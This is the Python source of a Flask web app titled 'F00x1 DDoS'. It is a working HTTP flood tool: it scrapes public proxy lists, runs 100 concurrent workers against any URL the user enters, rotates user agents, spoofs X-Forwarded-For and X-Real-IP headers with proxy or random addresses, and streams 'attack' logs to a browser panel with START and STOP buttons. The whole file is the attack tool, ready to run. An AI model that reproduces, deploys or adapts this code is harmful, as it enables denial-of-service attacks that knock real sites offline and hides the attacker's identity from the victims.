import asyncio
import json
import queue
import threading
import time
import random
import re
import string
import urllib.request
import urllib.error
import ssl
import os

import aiohttp
from flask import Flask, render_template_string, request, Response

app = Flask(__name__)

user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.93 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0",
    "Mozilla/5.0 (Linux; Android 11; SM-G981B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.210 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/47.0.2526.111 Safari/537.36",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:65.0) Gecko/20100101 Firefox/65.0",
    "Mozilla/5.0 (iPad; CPU OS 13_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/80.0.3987.95 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 10; Pixel 3 XL) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.106 Mobile Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.121 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.69 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 11_2_3) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.90 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/100.0.4896.127 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 12; SM-G998B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/98.0.4758.102 Mobile Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.114 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.93 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0",
    "Mozilla/5.0 (Linux; Android 11; SM-G981B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.210 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/47.0.2526.111 Safari/537.36",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:65.0) Gecko/20100101 Firefox/65.0",
    "Mozilla/5.0 (iPad; CPU OS 13_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/80.0.3987.95 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 10; Pixel 3 XL) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.106 Mobile Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.121 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.69 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 11_2_3) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.90 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/100.0.4896.127 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 12; SM-G998B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/98.0.4758.102 Mobile Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.114 Safari/537.36",
]

try:
    if os.path.exists("user.txt"):
        with open("user.txt", "r", encoding="utf-8", errors="ignore") as f:
            user_agents += [line.strip() for line in f if line.strip()]
except Exception:
    pass

proxy_sources = [
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all",
    "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies.txt",
    "https://raw.githubusercontent.com/mmpx12/proxy-list/master/proxies.txt",
    "https://raw.githubusercontent.com/hendrikbgr/Free-Proxy-List/main/proxies.txt",
    "https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt",
    "https://raw.githubusercontent.com/B4RC0DE-TM/proxy-list/main/HTTP.txt",
    "https://raw.githubusercontent.com/zevtyardt/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/Zaeem20/FREE_PROXIES_LIST/master/http.txt",
    "https://raw.githubusercontent.com/ProxyScraper/ProxyScraper/main/http.txt",
    "https://raw.githubusercontent.com/HyperBeats/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/userxd001/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt",
    "https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS4_RAW.txt",
    "https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS5_RAW.txt",
    "https://raw.githubusercontent.com/ProxyScraper/ProxyScraper/main/socks4.txt",
    "https://raw.githubusercontent.com/ProxyScraper/ProxyScraper/main/socks5.txt",
    "https://raw.githubusercontent.com/B4RC0DE-TM/proxy-list/main/SOCKS4.txt",
    "https://raw.githubusercontent.com/B4RC0DE-TM/proxy-list/main/SOCKS5.txt",
    "https://raw.githubusercontent.com/HyperBeats/proxy-list/main/socks4.txt",
    "https://raw.githubusercontent.com/HyperBeats/proxy-list/main/socks5.txt",
    "https://raw.githubusercontent.com/Zaeem20/FREE_PROXIES_LIST/master/socks4.txt",
    "https://raw.githubusercontent.com/Zaeem20/FREE_PROXIES_LIST/master/socks5.txt",
    "https://www.proxy-list.download/api/v1/get?type=http",
    "https://api.proxyscrape.com/?request=displayproxies&protocol=http",
    "https://proxyspace.pro/http.txt",
    "https://multiproxy.org/txt_all/proxy.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/https.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks4.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks5.txt",
    "https://raw.githubusercontent.com/hookzof/socks5_list/master/proxy.txt",
    "https://raw.githubusercontent.com/sunny9577/proxy-scraper/master/proxies.txt",
    "https://raw.githubusercontent.com/Volodichev/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/Volodichev/proxy-list/main/socks4.txt",
    "https://raw.githubusercontent.com/Volodichev/proxy-list/main/socks5.txt",
    "https://raw.githubusercontent.com/almroot/proxylist/master/list.txt",
    "https://raw.githubusercontent.com/roetsec/proxy-list/master/http.txt",
    "https://raw.githubusercontent.com/roetsec/proxy-list/master/socks4.txt",
    "https://raw.githubusercontent.com/roetsec/proxy-list/master/socks5.txt",
    "https://raw.githubusercontent.com/MuRongPIG/Proxy-Master/main/http.txt",
    "https://raw.githubusercontent.com/MuRongPIG/Proxy-Master/main/socks4.txt",
    "https://raw.githubusercontent.com/MuRongPIG/Proxy-Master/main/socks5.txt",
    "https://raw.githubusercontent.com/Anonym0usWork1221/Free-Proxies/main/proxy_files/http_proxies.txt",
    "https://raw.githubusercontent.com/Anonym0usWork1221/Free-Proxies/main/proxy_files/https_proxies.txt",
    "https://raw.githubusercontent.com/Anonym0usWork1221/Free-Proxies/main/proxy_files/socks4_proxies.txt",
    "https://raw.githubusercontent.com/Anonym0usWork1221/Free-Proxies/main/proxy_files/socks5_proxies.txt",
    "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/all/data.txt",
    "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/http/data.txt",
    "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/socks4/data.txt",
    "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/socks5/data.txt",
    "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/http/http.txt",
    "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/https/https.txt",
    "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/socks4/socks4.txt",
    "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/socks5/socks5.txt",
    "https://raw.githubusercontent.com/ProxyDown/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/ProxyDown/proxy-list/main/https.txt",
    "https://raw.githubusercontent.com/ProxyDown/proxy-list/main/socks4.txt",
    "https://raw.githubusercontent.com/ProxyDown/proxy-list/main/socks5.txt",
    "https://raw.githubusercontent.com/mertguvencli/http-proxy-list/main/proxy-list/data.txt",
    "https://raw.githubusercontent.com/elliottophellia/yakumo/master/results/http/global/http_checked.txt",
    "https://raw.githubusercontent.com/elliottophellia/yakumo/master/results/https/global/https_checked.txt",
    "https://raw.githubusercontent.com/prxchk/proxy-list/main/http.txt",
    "https://raw.githubusercontent.com/prxchk/proxy-list/main/socks4.txt",
    "https://raw.githubusercontent.com/prxchk/proxy-list/main/socks5.txt",
]

state = {"running": False, "success": 0, "fail": 0, "target": "", "start_time": 0.0, "requests_left": 0}
log_queue = queue.Queue(maxsize=5000)
stop_event = threading.Event()
loop_holder = {"loop": None, "task": None}
log_generation = {"id": 0}

def log(msg, gen_id=None):
    try:
        log_queue.put_nowait(json.dumps({"id": gen_id if gen_id is not None else log_generation["id"], "msg": msg}))
    except queue.Full:
        pass

class Engine:
    def __init__(self, target_url, num_requests):
        self.target = target_url
        self.num_requests = num_requests
        self.max_concurrent = 100
        self.ips = []
        self.ips_lock = asyncio.Lock()

    async def fetch_proxies(self, session, url):
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=5)) as r:
                text = await r.text()
                return re.findall(r"\b(?:[0-9]{1,3}\.){3}[0-9]{1,3}:\d+\b", text)
        except Exception:
            return []

    async def background_fetch(self, gen_id):
        log("Fetching proxy list...", gen_id)
        conn = aiohttp.TCPConnector(ssl=False, limit=20)
        async with aiohttp.ClientSession(connector=conn) as s:
            lists = await asyncio.gather(*[self.fetch_proxies(s, u) for u in proxy_sources])
        new_ips = [ip for sub in lists for ip in sub]
        if len(new_ips) < 500:
            new_ips.extend([f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(0,255)}" for _ in range(500)])
        async with self.ips_lock:
            self.ips.extend(new_ips)
        log(f"Loaded {len(new_ips)} proxies", gen_id)

    async def get_ip(self):
        async with self.ips_lock:
            if self.ips:
                return random.choice(self.ips)
        return f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(0,255)}"

    async def send(self, session, gen_id):
        if state["requests_left"] <= 0:
            stop_event.set()
            return

        ip = await self.get_ip()
        headers = {
            "User-Agent": random.choice(user_agents),
            "X-Forwarded-For": ip,
            "X-Real-IP": ip,
            "Accept": "*/*",
            "Cache-Control": "no-cache",
            "Connection": "keep-alive"
        }
        try:
            async with session.get(self.target, headers=headers, timeout=aiohttp.ClientTimeout(total=3)) as r:
                state["success"] += 1
                state["requests_left"] -= 1
                log(f"{ip} | {self.target} | successfully (Code: {r.status})", gen_id)
        except Exception:
            state["fail"] += 1
            state["requests_left"] -= 1
            log(f"{ip} | {self.target} | failed", gen_id)

    async def worker(self, session, gen_id):
        while not stop_event.is_set():
            await self.send(session, gen_id)
            await asyncio.sleep(0.01)

    async def run(self, gen_id):
        asyncio.create_task(self.background_fetch(gen_id))
        conn = aiohttp.TCPConnector(limit=150, ssl=False)
        async with aiohttp.ClientSession(connector=conn) as s:
            workers = [self.worker(s, gen_id) for _ in range(self.max_concurrent)]
            await asyncio.gather(*workers, return_exceptions=True)
        log("Attack completed.", gen_id)

def run_engine(target, num_requests):
    gen_id = log_generation["id"] + 1
    log_generation["id"] = gen_id

    while not log_queue.empty():
        try: log_queue.get_nowait()
        except queue.Empty: break

    state.update(running=True, success=0, fail=0, target=target, start_time=time.time(), requests_left=num_requests)
    stop_event.clear()
    engine = Engine(target, num_requests)

    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    loop_holder["loop"] = loop

    async def main():
        task = asyncio.current_task()
        loop_holder["task"] = task
        try:
            await engine.run(gen_id)
        except asyncio.CancelledError:
            pass
        finally:
            loop_holder["task"] = None

    try:
        loop.run_until_complete(main())
    except Exception:
        pass
    finally:
        try:
            pending = asyncio.all_tasks(loop)
            for t in pending: t.cancel()
            if pending: loop.run_until_complete(asyncio.gather(*pending, return_exceptions=True))
        except Exception:
            pass
        loop.close()
        loop_holder["loop"] = None
        state["running"] = False

INDEX_HTML = """
<!doctype html>
<html lang="en" dir="ltr">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>F00x1 DDoS</title>
<link href="https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;700;800&display=swap" rel="stylesheet">
<style>
  :root {
    --red: #ff2b4d; --green: #00ff9d; --bg: #04060a; --panel: rgba(10, 14, 20, 0.72);
    --border: rgba(0, 255, 157, 0.14); --text: #c8fce5;
  }
  * { box-sizing: border-box; -webkit-tap-highlight-color: transparent; }
  body {
    font-family: 'JetBrains Mono', monospace; background: var(--bg); color: var(--text);
    padding: 18px 14px 40px; min-height: 100vh;
    background: radial-gradient(circle at 15% 0%, rgba(255, 43, 77, 0.10), transparent 45%), var(--bg);
  }
  #matrix { position: fixed; inset: 0; width: 100%; height: 100%; z-index: 0; opacity: 0.14; pointer-events: none; }
  .wrap { position: relative; z-index: 1; max-width: 640px; margin: 0 auto; }
  header { text-align: center; margin-bottom: 22px; }
  h1 { font-size: 26px; font-weight: 800; margin: 0; letter-spacing: 6px; color: var(--red); text-shadow: 0 0 10px rgba(255, 43, 77, 0.8); }
  .card { background: var(--panel); border: 1px solid var(--border); border-radius: 14px; padding: 16px; margin-bottom: 14px; }
  .card-label { font-size: 10px; letter-spacing: 3px; color: #0a5c3a; margin-bottom: 10px; text-transform: uppercase; }
  .field { width: 100%; padding: 14px; border-radius: 10px; border: 1px solid var(--border); background: rgba(0, 0, 0, 0.35); color: var(--green); font-family: inherit; font-size: 14px; outline: none; margin-bottom: 10px;}
  .field:focus { border-color: var(--green); box-shadow: 0 0 0 3px rgba(0, 255, 157, 0.1); }
  .btn-row { display: flex; gap: 10px; margin-top: 14px; }
  .btn { flex: 1; padding: 16px; border-radius: 12px; border: 1px solid; background: transparent; font-family: inherit; font-size: 13px; font-weight: 800; letter-spacing: 2px; cursor: pointer; transition: 0.2s; }
  .btn-start { border-color: var(--green); color: var(--green); }
  .btn-start:hover:not(:disabled) { background: var(--green); color: #021b0e; box-shadow: 0 0 20px rgba(0, 255, 157, 0.4); }
  .btn-stop { border-color: var(--red); color: var(--red); }
  .btn-stop:hover:not(:disabled) { background: var(--red); color: #1a0308; box-shadow: 0 0 20px rgba(255, 43, 77, 0.4); }
  .btn:disabled { opacity: 0.3; cursor: not-allowed; }
  .log-card { padding: 0; }
  .log-head { padding: 12px 16px; border-bottom: 1px solid var(--border); font-size: 10px; color: #0a5c3a; letter-spacing: 2px; }
  #log { height: 45vh; overflow-y: auto; padding: 12px 16px; font-size: 11px; line-height: 1.6; word-break: break-all; }
  #log::-webkit-scrollbar { width: 4px; } #log::-webkit-scrollbar-thumb { background: var(--green); }
  .line { display: flex; gap: 8px; margin-bottom: 4px; }
  .line.ok { color: var(--green); } .line.fail { color: var(--red); }
</style>
</head>
<body>
<canvas id="matrix"></canvas>
<div class="wrap">
  <header>
    <h1>F00x1 DDoS</h1>
    <div style="font-size:10px; color:#0a5c3a; letter-spacing:3px; margin-top:6px;">high-performance stress engine</div>
  </header>
  <div class="card">
    <div class="card-label">// target configuration</div>
    <input type="text" id="target" class="field" placeholder="https://target.com">
    <input type="number" id="requests" class="field" placeholder="Number of requests" value="1000">
    <div class="btn-row">
      <button id="btn-start" class="btn btn-start" onclick="startAttack()">START</button>
      <button id="btn-stop" class="btn btn-stop" onclick="stopAttack()" disabled>STOP</button>
    </div>
  </div>
  <div class="card log-card">
    <div class="log-head">// output stream</div>
    <div id="log"><div class="empty">awaiting input...</div></div>
  </div>
</div>
<script>
const canvas = document.getElementById('matrix'); const ctx = canvas.getContext('2d');
let cols, drops; const chars = 'アイウエオ0123456789ABCDEF'.split('');
function resize() { canvas.width = window.innerWidth; canvas.height = window.innerHeight; cols = Math.floor(canvas.width / 16); drops = Array(cols).fill(1); }
resize(); window.addEventListener('resize', resize);
setInterval(() => {
  ctx.fillStyle = 'rgba(4, 6, 10, 0.09)'; ctx.fillRect(0, 0, canvas.width, canvas.height);
  ctx.font = '15px monospace';
  for (let i = 0; i < drops.length; i++) {
    ctx.fillStyle = Math.random() > 0.99 ? '#ff2b4d' : '#00ff9d';
    ctx.fillText(chars[Math.floor(Math.random() * chars.length)], i * 16, drops[i] * 16);
    if (drops[i] * 16 > canvas.height && Math.random() > 0.975) drops[i] = 0;
    drops[i]++;
  }
}, 60);

const logBox = document.getElementById('log'); const btnStart = document.getElementById('btn-start'); const btnStop = document.getElementById('btn-stop');
let emptyRemoved = false;
function appendLine(text, isOk) {
  if (!emptyRemoved) { logBox.innerHTML = ''; emptyRemoved = true; }
  const line = document.createElement('div');
  line.className = 'line ' + (isOk ? 'ok' : 'fail');
  line.innerText = '> ' + text; logBox.appendChild(line); logBox.scrollTop = logBox.scrollHeight;
  while (logBox.childNodes.length > 400) logBox.removeChild(logBox.firstChild);
}
async function startAttack() {
  const target = document.getElementById('target').value.trim();
  const reqs = document.getElementById('requests').value;
  if (!target) return alert('Target required');
  logBox.innerHTML = '<div class="empty">connecting...</div>'; emptyRemoved = false;
  const fd = new FormData(); fd.append('target', target); fd.append('requests', reqs);
  await fetch('/start', { method: 'POST', body: fd });
}
async function stopAttack() { await fetch('/stop', { method: 'POST' }); }
const es = new EventSource('/stream');
es.onmessage = (e) => {
  const d = JSON.parse(e.data);
  btnStart.disabled = d.running; btnStop.disabled = !d.running;
  if (d.logs) d.logs.forEach(l => appendLine(l.msg, l.msg.includes('successfully')));
};
</script>
</body>
</html>
"""

@app.route("/")
def index():
    return render_template_string(INDEX_HTML)

@app.route("/start", methods=["POST"])
def start():
    if state["running"]: return {"ok": False, "msg": "Already running"}
    target = request.form.get("target", "").strip()
    reqs = int(request.form.get("requests", 1000))
    if not target.startswith(("http://", "https://")): target = "http://" + target
    threading.Thread(target=run_engine, args=(target, reqs), daemon=True).start()
    return {"ok": True}

@app.route("/stop", methods=["POST"])
def stop():
    stop_event.set()
    task = loop_holder.get("task"); loop = loop_holder.get("loop")
    if task and loop:
        try: loop.call_soon_threadsafe(task.cancel)
        except: pass
    log_generation["id"] += 1
    return {"ok": True}

@app.route("/stream")
def stream():
    def gen():
        while True:
            time.sleep(0.3)
            payload = {"running": state["running"], "gen": log_generation["id"], "logs": []}
            for _ in range(100):
                try: payload["logs"].append(json.loads(log_queue.get_nowait()))
                except queue.Empty: break
            yield f"data: {json.dumps(payload)}\n\n"
            time.sleep(0.1)
    return Response(gen(), mimetype="text/event-stream")

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 8000))
    app.run(host="0.0.0.0", port=port, threaded=True)